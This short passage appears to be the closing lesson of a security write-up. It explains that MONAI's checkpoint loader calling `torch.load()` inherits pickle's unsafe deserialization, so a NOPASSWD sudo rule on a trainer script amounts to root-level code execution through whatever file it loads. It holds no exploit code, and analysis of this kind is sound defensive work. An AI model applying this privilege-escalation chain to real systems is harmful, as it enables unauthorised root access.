- "No safety flag on deserialization" isn't just a `pickle.loads()` problem. Any library built on top of it, here MONAI's checkpoint loader calling `torch.load()`, inherits the exact same primitive, and NOPASSWD sudo on a trainer script is really NOPASSWD sudo on whatever file it's told to deserialize.

<%= render("../../_partials/post-footer.html", { url, title, tags, prevPost, nextPost }) %>
